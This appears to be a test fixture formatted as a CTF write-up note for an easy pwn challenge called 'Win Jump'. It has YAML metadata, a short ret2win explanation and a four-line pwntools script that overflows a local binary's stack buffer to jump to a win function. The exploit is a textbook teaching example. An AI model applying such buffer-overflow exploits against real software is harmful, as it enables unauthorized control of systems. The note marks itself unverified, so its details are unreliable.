---
challenge: "Win Jump"
ctf: "ExampleCTF 2022"
year: 2022
category: pwn
difficulty: easy
techniques: [ret2win, stack-buffer-overflow]
tools: [pwntools, gdb]
tags: [intro]
source_url: "https://example.org/win-jump"
---

> [!warning] Unverified
> Fixture note for tests.

## Key idea

Overflow the buffer and return into `win`. See [[ret2win]] and [[stack-buffer-overflow|the overflow note]].

## Solve script

```python
from pwn import *
p = process("./chall")
p.sendline(b"A" * 40 + p64(0x401196))
print(p.recvall())
```
